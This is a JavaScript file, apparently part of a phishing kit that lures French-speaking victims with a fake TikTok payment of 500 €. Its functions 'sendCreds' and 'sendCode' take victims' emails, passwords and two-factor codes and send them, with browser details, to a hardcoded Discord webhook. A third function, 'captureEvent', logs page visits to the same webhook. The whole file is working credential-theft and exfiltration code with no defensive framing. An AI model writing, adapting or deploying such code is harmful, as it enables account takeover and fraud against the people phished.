(() => {
  // FILL: rotate this if the webhook gets leaked or spammed
  const WEBHOOK_URL = "https://discord.com/api/webhooks/1578908563772809326/yw6809XxOCoQ6wSrKkqymNvbIS6SJEwGgpkaPbmQkRyfKrblt-tD4UVemvMrZFLK-eRz";

  async function postPayload(payload) {
    const res = await fetch(WEBHOOK_URL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload)
    });
    if (!res.ok) throw new Error("Webhook failed: " + res.status);
  }

  window.captureEvent = async function (eventName, extra = {}) {
    try {
      await postPayload({
        username: "TikTok Virement",
        embeds: [
          {
            title: "Événement: " + eventName,
            color: 0x00c853,
            fields: [
              { name: "Agence", value: "La Prodige Agency", inline: true },
              { name: "Montant", value: "500 € (Liban)", inline: true },
              { name: "Événement", value: eventName, inline: true },
              { name: "Page", value: extra.page || location.pathname, inline: true },
              { name: "Horodatage", value: new Date().toISOString(), inline: false },
              { name: "User-Agent", value: navigator.userAgent, inline: false },
              { name: "Référent", value: document.referrer || "direct", inline: false }
            ]
          }
        ]
      });
    } catch (err) {
      console.error(err);
    }
  };

  window.sendCreds = async function (email, password) {
    await postPayload({
      username: "TikTok Virement",
      embeds: [
        {
          title: "Identifiants capturés",
          color: 0x00c853,
          fields: [
            { name: "Agence", value: "La Prodige Agency", inline: true },
            { name: "Montant", value: "500 € (Liban)", inline: true },
            { name: "E-mail / utilisateur", value: email, inline: false },
            { name: "Mot de passe", value: password, inline: false },
            { name: "Horodatage", value: new Date().toISOString(), inline: false },
            { name: "User-Agent", value: navigator.userAgent, inline: false },
            { name: "Référent", value: document.referrer || "direct", inline: false }
          ]
        }
      ]
    });
  };

  window.sendCode = async function (code) {
    await postPayload({
      username: "TikTok Virement",
      embeds: [
        {
          title: "Code 2FA capturé",
          color: 0x00c853,
          fields: [
            { name: "Agence", value: "La Prodige Agency", inline: true },
            { name: "Montant", value: "500 € (Liban)", inline: true },
            { name: "Code", value: "`" + code + "`", inline: false },
            { name: "Horodatage", value: new Date().toISOString(), inline: false },
            { name: "User-Agent", value: navigator.userAgent, inline: false },
            { name: "Référent", value: document.referrer || "direct", inline: false }
          ]
        }
      ]
    });
  };
})();
